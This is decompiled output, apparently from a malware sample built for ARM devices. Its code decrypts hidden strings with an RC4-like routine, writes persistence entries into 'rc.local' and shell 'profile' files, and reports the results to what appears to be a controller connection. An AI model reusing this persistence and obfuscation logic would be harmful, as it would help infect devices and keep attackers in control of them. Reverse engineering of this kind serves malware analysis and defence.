    iVar9 = FUN_000626fc(iVar12,pbVar24);
    FUN_00039b20(abStack_238);
    uVar3 = (uint)*(ushort *)(iVar17 + 0x1e4);
    FUN_00036ff0(abStack_128,abStack_238,0x100);
    if (uVar3 != 0) {
      iVar11 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar4 = 1;
      do {
        iVar11 = (iVar11 + 1) % 0x100;
        bVar19 = abStack_128[iVar11];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar11 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_128[sVar1];
        abStack_128[iVar11] = abStack_128[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_128[bVar13] = bVar19;
        uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar10 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar10;
        uVar3 = uVar3 - 1;
        uVar10 = abStack_128
                 [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                 uVar4;
        uVar21 = uVar10 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar10 << 3) | (byte)(uVar21 >> 5));
        pbVar24 = pbVar24 + 1;
      } while (uVar3 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1e6) = 1;
    if (iVar9 == 0) {
      thunk_FUN_0005b784(iVar12);
      iVar17 = FUN_0005b27c(pbVar23,0x441,0x1a4);
      if (iVar17 == -1) {
        bVar20 = false;
        goto LAB_00049a2c;
      }
      goto LAB_000499e0;
    }
    iVar17 = FUN_000621e4(local_1258);
    iVar11 = thunk_FUN_0005c234(iVar17 + iVar8);
    if (iVar11 == 0) {
      thunk_FUN_0005b784(iVar12);
      bVar20 = false;
    }
    else {
      iVar18 = iVar9 - iVar12;
      FUN_00036ff0(iVar11,iVar12,iVar18);
      FUN_00036ff0(iVar11 + iVar18,local_1258,iVar17);
      FUN_00036ff0(iVar11 + iVar18 + iVar17,iVar9,iVar8 - iVar18);
      thunk_FUN_0005b784(iVar12);
      iVar17 = FUN_0005b27c(pbVar23,0x241,uVar25);
      if (iVar17 == -1) {
        bVar20 = false;
      }
      else {
        iVar12 = FUN_000621e4(iVar11);
        if (iVar12 == 0) {
          bVar20 = true;
        }
        else {
          iVar8 = FUN_00063ae8(iVar17,iVar11,iVar12);
          bVar20 = iVar8 == iVar12;
        }
        FUN_00063784(iVar17);
      }
      thunk_FUN_0005b784(iVar11);
    }
  }
LAB_00049a2c:
  FUN_0004aa9c(puVar5,"rc.local",bVar20);
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x1b6) != '\0') {
    FUN_00039b20(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1b0);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1b4);
    FUN_00036ff0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1b6) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1b0);
  FUN_00039b20(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1b4);
  FUN_00036ff0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    pbVar24 = pbVar23;
    uVar3 = 1;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar25 = uVar25 - 1;
      uVar3 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar4
      ;
      uVar10 = uVar3 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
      uVar3 = uVar4;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1b6) = 1;
  iVar12 = FUN_0004a9f4(pbVar23,local_22f0);
  iVar17 = DAT_0008723c;
  if (iVar12 == 0) {
    if (*(char *)(DAT_0008723c + 0x1d6) != '\0') {
      FUN_00039b20(local_1258);
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1d4);
      FUN_00036ff0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_238[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar12] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 0;
    }
    FUN_0005ea00(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1d0),local_22f0);
    iVar17 = DAT_0008723c;
    if (*(char *)(DAT_0008723c + 0x1d6) == '\0') {
      FUN_00039b20(abStack_238);
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1d4);
      FUN_00036ff0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_128[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar12] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 1;
    }
    iVar17 = FUN_0005b27c(pbVar23,0x441,0x1a4);
    if (iVar17 == -1) {
      bVar20 = false;
    }
    else {
      iVar12 = FUN_000621e4(local_1258);
      if (iVar12 == 0) {
        bVar20 = true;
      }
      else {
        iVar8 = FUN_00063ae8(iVar17,local_1258,iVar12);
        bVar20 = iVar8 == iVar12;
      }
      FUN_00063784(iVar17);
    }
  }
  FUN_0004aa9c(puVar5,&DAT_00013fe7,bVar20);
  iVar17 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x1be) != '\0') {
    FUN_00039b20(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1b8);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1bc);
    FUN_00036ff0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1be) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1b8);
  FUN_00039b20(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1bc);
  FUN_00036ff0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    uVar3 = 1;
    pbVar24 = pbVar23;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar3 = uVar4;
      uVar25 = uVar25 - 1;
      uVar4 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar3
      ;
      uVar10 = uVar4 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1be) = 1;
  iVar17 = FUN_0004a9f4(pbVar23,local_22f0);
  if (iVar17 == 0) {
    iVar12 = FUN_0006375c(pbVar23,0);
    iVar17 = DAT_0008723c;
    if (*(char *)(DAT_0008723c + 0x1d6) != '\0') {
      FUN_00039b20(local_1258);
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1d4);
      FUN_00036ff0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar8 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar8 = (iVar8 + 1) % 0x100;
          bVar19 = abStack_238[iVar8];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar8 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar8] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 0;
    }
    FUN_0005ea00(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1d0),local_22f0);
    iVar17 = DAT_0008723c;
    puVar22 = (ushort *)(DAT_0008723c + 0x1d4);
    if (*(char *)(DAT_0008723c + 0x1d6) == '\0') {
      FUN_00039b20(abStack_238);
      uVar25 = (uint)*puVar22;
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      FUN_00036ff0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar8 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar8 = (iVar8 + 1) % 0x100;
          bVar19 = abStack_128[iVar8];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar8 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar8] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          uVar3 = uVar4;
          pbVar24 = pbVar24 + 1;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 1;
    }
    if (iVar12 == 0) {
      iVar17 = FUN_0005b27c(pbVar23,0x441,0x1a4);
      if (iVar17 != -1) {
        iVar12 = FUN_000621e4(local_1258);
        if (iVar12 == 0) {
          bVar20 = true;
        }
        else {
          iVar8 = FUN_00063ae8(iVar17,local_1258,iVar12);
          bVar20 = iVar8 == iVar12;
        }
        FUN_00063784(iVar17);
        goto LAB_0004a950;
      }
    }
    else {
      if (*(char *)(iVar17 + 0x1de) != '\0') {
        FUN_00039b20(abStack_238);
        uVar25 = (uint)*(ushort *)(iVar17 + 0x1dc);
        pbVar24 = *(byte **)(iVar17 + 0x1d8);
        FUN_00036ff0(abStack_128,abStack_238,0x100);
        if (uVar25 != 0) {
          iVar12 = 0;
          bVar13 = 0;
          cVar16 = '\0';
          uVar3 = 1;
          do {
            iVar12 = (iVar12 + 1) % 0x100;
            bVar19 = abStack_128[iVar12];
            bVar13 = bVar19 + bVar13;
            sVar1 = (short)iVar12 + (ushort)bVar13;
            sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
            bVar2 = abStack_128[sVar1];
            abStack_128[iVar12] = abStack_128[bVar13];
            cVar16 = bVar2 + cVar16;
            abStack_128[bVar13] = bVar19;
            uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
            if (-1 < (int)uVar3) {
              uVar4 = uVar3 >> 0x1f | uVar3 << 1;
            }
            uVar3 = uVar4;
            uVar25 = uVar25 - 1;
            uVar4 = abStack_128
                    [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                    uVar3;
            uVar10 = uVar4 & 0xff;
            *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
            pbVar24 = pbVar24 + 1;
          } while (uVar25 != 0);
        }
        *(undefined1 *)(iVar17 + 0x1de) = 0;
      }
      uVar15 = *(undefined4 *)(iVar17 + 0x1d8);
      iVar12 = FUN_000621e4(uVar15);
      iVar8 = FUN_000621e4(local_1258);
      iVar9 = thunk_FUN_0005c234(iVar8 + iVar12 + 1);
      iVar17 = DAT_0008723c;
      if (iVar9 != 0) {
        FUN_00036ff0(iVar9,uVar15,iVar12);
        FUN_00036ff0(iVar9 + iVar12,local_1258,iVar8);
        bVar20 = false;
        *(undefined1 *)(iVar9 + iVar8 + iVar12) = 0;
        iVar17 = DAT_0008723c;
        if (*(char *)(DAT_0008723c + 0x1de) == '\0') {
          FUN_00039b20(abStack_238);
          pbVar24 = *(byte **)(iVar17 + 0x1d8);
          uVar25 = (uint)*(ushort *)(iVar17 + 0x1dc);
          FUN_00036ff0(abStack_128,abStack_238,0x100);
          if (uVar25 != 0) {
            iVar12 = 0;
            bVar13 = 0;
            cVar16 = '\0';
            uVar3 = 1;
            do {
              iVar12 = (iVar12 + 1) % 0x100;
              bVar19 = abStack_128[iVar12];
              bVar13 = bVar19 + bVar13;
              sVar1 = (short)iVar12 + (ushort)bVar13;
              sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
              bVar2 = abStack_128[sVar1];
              abStack_128[iVar12] = abStack_128[bVar13];
              cVar16 = bVar2 + cVar16;
              abStack_128[bVar13] = bVar19;
              uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
              if (-1 < (int)uVar3) {
                uVar4 = uVar3 >> 0x1f | uVar3 << 1;
              }
              uVar25 = uVar25 - 1;
              uVar3 = abStack_128
                      [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff]
                      ^ uVar4;
              uVar10 = uVar3 & 0xff;
              *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5))
              ;
              pbVar24 = pbVar24 + 1;
              uVar3 = uVar4;
            } while (uVar25 != 0);
          }
          *(undefined1 *)(iVar17 + 0x1de) = 1;
        }
        iVar17 = FUN_0005b27c(pbVar23,0x441,0x1a4);
        if (iVar17 != -1) {
          iVar12 = FUN_000621e4(iVar9);
          if (iVar12 == 0) {
            bVar20 = true;
          }
          else {
            iVar8 = FUN_00063ae8(iVar17,iVar9,iVar12);
            bVar20 = iVar8 == iVar12;
          }
          FUN_00063784(iVar17);
        }
        thunk_FUN_0005b784(iVar9);
        goto LAB_0004a950;
      }
      if (*(char *)(DAT_0008723c + 0x1de) == '\0') {
        FUN_00039b20(abStack_238);
        pbVar23 = *(byte **)(iVar17 + 0x1d8);
        uVar25 = (uint)*(ushort *)(iVar17 + 0x1dc);
        FUN_00036ff0(abStack_128,abStack_238,0x100);
        if (uVar25 != 0) {
          iVar12 = 0;
          bVar13 = 0;
          cVar16 = '\0';
          uVar3 = 1;
          do {
            iVar12 = (iVar12 + 1) % 0x100;
            bVar19 = abStack_128[iVar12];
            bVar13 = bVar19 + bVar13;
            sVar1 = (short)iVar12 + (ushort)bVar13;
            sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
            bVar2 = abStack_128[sVar1];
            abStack_128[iVar12] = abStack_128[bVar13];
            cVar16 = bVar2 + cVar16;
            abStack_128[bVar13] = bVar19;
            uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
            if (-1 < (int)uVar3) {
              uVar4 = uVar3 >> 0x1f | uVar3 << 1;
            }
            uVar25 = uVar25 - 1;
            uVar3 = abStack_128
                    [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                    uVar4;
            uVar10 = uVar3 & 0xff;
            *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
            pbVar23 = pbVar23 + 1;
            uVar3 = uVar4;
          } while (uVar25 != 0);
        }
        *(undefined1 *)(iVar17 + 0x1de) = 1;
      }
    }
    bVar20 = false;
  }
LAB_0004a950:
  FUN_0004aa9c(puVar5,"profile",bVar20);
  local_1256 = (undefined2)puVar5[2];
  local_1258[0] = 0xcb;
  FUN_00063ae8(DAT_000872dc,local_1258,4);
  FUN_00063ae8(DAT_000872dc,*puVar5,puVar5[2]);
  thunk_FUN_0005b784(puVar5[1]);
  thunk_FUN_0005b784(puVar5);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0004a9f4 @ 0004a9f4
// ---------------------------------------------------------

int FUN_0004a9f4(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar3 = 0;
  iVar1 = FUN_0005b27c(param_1,0);
  if (iVar1 != -1) {
    iVar2 = thunk_FUN_0005c234(0x2001);
    if (iVar2 == 0) {
      FUN_00063784(iVar1);
      return 0;
    }
    iVar3 = FUN_000639c4(iVar1,iVar2,0x2000);
    FUN_00063784(iVar1);
    if (iVar3 == -1 || iVar3 + 1 < 0 != SCARRY4(iVar3,1)) {
      thunk_FUN_0005b784(iVar2);
      return 0;
    }
    *(undefined1 *)(iVar2 + iVar3) = 0;
    iVar3 = FUN_000626fc(iVar2,param_2);
    thunk_FUN_0005b784(iVar2);
    if (iVar3 != 0) {
      iVar3 = 1;
    }
  }
  return iVar3;
}


// ---------------------------------------------------------
// Function: FUN_0004aa9c @ 0004aa9c
// ---------------------------------------------------------

void FUN_0004aa9c(int *param_1,undefined4 param_2,undefined1 param_3)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  
  uVar1 = FUN_000621e4(param_2);
  if (param_1 != (int *)0x0) {
    iVar2 = FUN_0005d0b8(*param_1,param_1[2] + 4);
    if (iVar2 == 0) {
      iVar2 = *param_1;
      iVar3 = param_1[2];
    }
    else {
      iVar3 = param_1[2];
      *param_1 = iVar2;
      *(uint *)(iVar2 + iVar3) =
           uVar1 << 0x18 | (uVar1 >> 8 & 0xff) << 0x10 | (uVar1 >> 0x10 & 0xff) << 8 | uVar1 >> 0x18
      ;
      iVar3 = iVar3 + 4;
      param_1[2] = iVar3;
    }
    if (uVar1 != 0) {
      iVar2 = FUN_0005d0b8(iVar2,iVar3 + uVar1);
      if (iVar2 == 0) {
        iVar2 = *param_1;
        iVar3 = param_1[2];
      }
      else {
        iVar3 = param_1[2];
        *param_1 = iVar2;
        FUN_00036ff0(iVar2 + iVar3,param_2,uVar1);
        iVar3 = iVar3 + uVar1;
        param_1[2] = iVar3;
      }
    }
    iVar2 = FUN_0005d0b8(iVar2,iVar3 + 1);
    if (iVar2 != 0) {
      iVar3 = param_1[2];
      *param_1 = iVar2;
      *(undefined1 *)(iVar2 + iVar3) = param_3;
      param_1[2] = iVar3 + 1;
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0004ab80 @ 0004ab80
// ---------------------------------------------------------

void FUN_0004ab80(void)

{
  short sVar1;
  char cVar2;
  char cVar3;
  undefined2 uVar4;
  longlong lVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined4 uVar13;
  undefined4 uVar14;
  undefined4 uVar15;
  undefined *puVar16;
  undefined1 uVar17;
  undefined2 uVar18;
  int iVar19;
  uint uVar20;
  int iVar21;
  undefined2 *puVar22;
  undefined4 *puVar23;
  uint uVar24;
  int iVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  int iVar29;
  int iVar30;
  int iVar31;
  int iVar32;
  int iVar33;
  int iVar34;
  uint *puVar35;
  char *pcVar36;
  undefined1 *puVar37;
  undefined1 *puVar38;
  uint uVar39;
  uint uVar40;
  uint uVar41;
  byte bVar42;
  uint *puVar43;
  uint *extraout_r1;
  uint *extraout_r1_00;
  uint *extraout_r1_01;
  uint *puVar44;
  uint *puVar45;
  uint *puVar46;
  uint *puVar47;
  uint *puVar48;
  uint *puVar49;
  uint *puVar50;
  uint *puVar51;
  uint *puVar52;
  uint *puVar53;
  uint *puVar54;
  uint *puVar55;
  uint *puVar56;
  char *pcVar57;
  uint *extraout_r1_02;
  uint *extraout_r1_03;
  undefined4 uVar58;
  char *pcVar59;
  uint *extraout_r1_04;
  uint uVar60;
  char cVar61;
  byte bVar62;
  ushort uVar63;
  uint uVar64;
  uint uVar65;
  uint extraout_r2;
  uint extraout_r2_00;
  uint extraout_r2_01;
  uint uVar66;
  uint extraout_r2_02;
  uint extraout_r2_03;
  uint extraout_r2_04;
  uint uVar67;
  uint *puVar68;
  uint *puVar69;
  uint uVar70;
  uint uVar71;
  int *piVar72;
  undefined4 uVar73;
  uint uVar74;
  uint uVar75;
  uint uVar76;
  uint *puVar77;
  int *piVar78;
  uint uVar79;
  int *piVar80;
  uint *puVar81;
  undefined *puVar82;
  ushort *puVar83;
  uint uVar84;
  int *piVar85;
  uint uVar86;
  uint uVar87;
  uint uVar88;
  uint uVar89;
  uint *puVar90;
  byte *pbVar91;
  uint uVar92;
  uint uVar93;
  uint uVar94;
  bool bVar95;
  undefined1 auVar96 [16];
  undefined8 uVar97;
  int local_19d8;
  int local_19d4;
  int local_19d0;
  uint local_19b0;
  uint *local_19ac;
  uint *local_19a4;
  uint local_197c;
  uint local_1968 [4];
  uint local_1958;
  uint uStack_1954;
  uint local_1948;
  uint uStack_1944;
  uint local_1938;
  uint uStack_1934;
  uint local_1928;
  uint uStack_1924;
  uint local_1918;
  uint uStack_1914;
  uint local_1908;
  uint uStack_1904;
  uint local_18f8;
  uint uStack_18f4;
  uint local_18e8 [4];
  uint local_18d8;
  uint uStack_18d4;
  uint local_18c8;
  uint uStack_18c4;
  uint local_18b8;
  uint uStack_18b4;
  uint local_18a8;
  uint uStack_18a4;
  uint local_1898;
  uint uStack_1894;
  uint local_1888;
  uint uStack_1884;
  uint local_1878;
  uint uStack_1874;
  undefined1 auStack_1868 [4];
  uint uStack_1864;
  byte local_185d;
  uint local_185a;
  uint local_1856;
  ushort local_1852;
  ushort local_1850;
  ushort local_1846;
  int local_127c;
  undefined1 local_1278 [4];
  uint uStack_1274;
  char cStack_1270;
  undefined2 uStack_126f;
  undefined4 local_126c;
  uint local_1268;
  uint uStack_1264;
  uint local_1258;
  uint uStack_1254;
  uint local_1248;
  uint uStack_1244;
  uint local_1238;
  uint uStack_1234;
  uint local_1228;
  uint uStack_1224;
  uint local_1218;
  uint uStack_1214;
  uint local_1208;
  uint uStack_1204;
  uint uStack_11f8;
  uint uStack_11f4;
  undefined8 local_278;
  undefined8 uStack_270;
  uint local_268;
  uint uStack_264;
  uint local_258;
  uint uStack_254;
  uint local_248;
  uint uStack_244;
  uint local_238;
  uint uStack_234;
  uint local_228;
  uint uStack_224;
  uint local_218;
  uint uStack_214;
  uint local_208;
  uint uStack_204;
  uint uStack_1f8;
  uint uStack_1f4;
  undefined8 local_168 [34];
  
  iVar19 = thunk_FUN_0005c234(0x67d);
  if (iVar19 == 0) {
LAB_0004ac34:
    iVar19 = thunk_FUN_0005c234(0xdd1);
    if (iVar19 != 0) goto LAB_0004ac44;
LAB_0004acf0:
    iVar19 = thunk_FUN_0005c234(0x441);
joined_r0x0004acfc:
    if (iVar19 == 0) goto LAB_0004ad80;
LAB_0004ad00:
    uVar20 = 0;
    do {
      *(undefined1 *)(iVar19 + uVar20) = (&DAT_00015fd2)[uVar20 & 3] ^ (&DAT_0001567c)[uVar20];
      uVar20 = uVar20 + 1;
    } while (uVar20 != 0x440);
